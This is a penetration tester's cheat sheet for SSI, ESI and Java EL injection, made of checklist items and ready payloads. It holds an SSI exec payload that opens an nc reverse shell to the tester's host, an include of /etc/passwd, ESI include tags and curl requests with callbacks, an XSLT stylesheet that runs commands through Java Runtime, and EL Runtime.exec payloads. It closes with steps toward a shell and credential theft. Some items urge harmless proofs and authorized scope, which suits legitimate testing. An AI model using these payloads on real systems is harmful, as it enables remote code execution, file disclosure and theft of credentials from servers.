# SSI, ESI and EL injection

## SSI: is it parsed
<!--#echo var="DATE_LOCAL" -->
- [ ] A date comes back: the server parses SSI, so exec next
- [ ] Where: polls, guestbooks, error pages, and .shtml, .stm and .shtm URLs

## SSI: commands
<!--#exec cmd="id" -->
<!--#exec cmd="nc <LHOST> <LPORT> -e /bin/bash" -->
<!--#include virtual="/etc/passwd" -->
- [ ] My input has to survive the filter: a <!-- that comes back whole is the sign

## ESI: an edge or surrogate parses it
curl -sk -D - -o /dev/null <Scheme>://<WebHost>/THE-PAGE
- [ ] Surrogate-Control, Surrogate-Capability, Via, cache headers, a CDN or X-Powered-By: Esigate noted; a header is a lead, while only a processed tag proves injection
- [ ] Attacker-controlled content reflected through the edge, not merely in an origin response that bypasses the surrogate
A harmless include and callback on my HTTP listener:
printf 'ESI-PROOF\n' > proof.txt
python3 -m http.server <LPORT>
The tag submitted in the reflected field:
<esi:include src="http://<LHOST>:<LPORT>/proof.txt" />
For a form field, encoded without encoding the tag away in the rendered page:
curl -sk -i -X POST <Scheme>://<WebHost>/THE-PAGE --data-urlencode '<Param>=TKT-1234<esi:include src="http://<LHOST>:<LPORT>/proof.txt" />'
- [ ] My access log shows the surrogate fetching proof.txt, or ESI-PROOF is spliced into the response; save the raw request, reflected response and callback together
- [ ] HTTP and file includes are engine-dependent: internal URLs and local files are authorization-controlled proofs, not a promise that every ESI engine supports both
- [ ] A unique URL and marker used for cache tests; shared responses compared before and after, and only cache entries I own purged

## ESI: XSLT only where the engine supports it
- [ ] Esigate 5.2 and earlier has a user-specified XSLT include issue, CVE-2018-1000854; the exact engine and version verified instead of treating all ESI as RCE
A benign Xalan callback stylesheet for that specific engine family:
cat > esi.xsl <<'EOF'
<?xml version="1.0" ?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime">
<xsl:template match="/">
<xsl:variable name="cmd">ping -c 1 <LHOST></xsl:variable>
<xsl:variable name="rtObj" select="rt:getRuntime()"/>
<xsl:variable name="process" select="rt:exec($rtObj, $cmd)"/>
<xsl:value-of select="$process"/>
</xsl:template>
</xsl:stylesheet>
EOF
sudo tcpdump -ni tun0 icmp
The include, with a real XML-capable source path on the target:
<esi:include src="<Scheme>://<WebHost>/THE-PAGE" stylesheet="http://<LHOST>:<LPORT>/esi.xsl"></esi:include>
- [ ] One ICMP packet proves code execution; a fetched stylesheet without a ping only proves retrieval
- [ ] Absolute-form HTTP requests that break python3 -m http.server: a web server that accepts proxy-style requests used, and cache headers stripped where the engine requires it
- [ ] Command metacharacters fail through XML and URL layers: a short script fetched and then run as two deliberate steps, with each callback observed
- [ ] Other ESI implementations may include content without XSLT or Java extension functions; stop at the demonstrated include, SSRF, XSS or cache effect

## EL: is it evaluated, in Java
${7*7}
#{7*7}
*{7*7}
- [ ] 49 comes back: evaluated

## EL: further
${pageContext.request.getSession().getServletContext().getServerInfo()}
${T(java.lang.Runtime).getRuntime().exec('id')}
- [ ] Spring and Thymeleaf: T(x) to reach a class, and __${...}__::.x for preprocessing
- [ ] EL is the Java part of template injection: :Pb ssti

## If it fails
- [ ] The payload comes back as text: no injection, once the HTML-entity forms are tried too
- [ ] exec blocked but echo and include work: file read only, so configs for credentials

## Next
- [ ] Commands: a shell, :Pb shells
- [ ] Credentials from configs: :Pb linux-creds once on the host
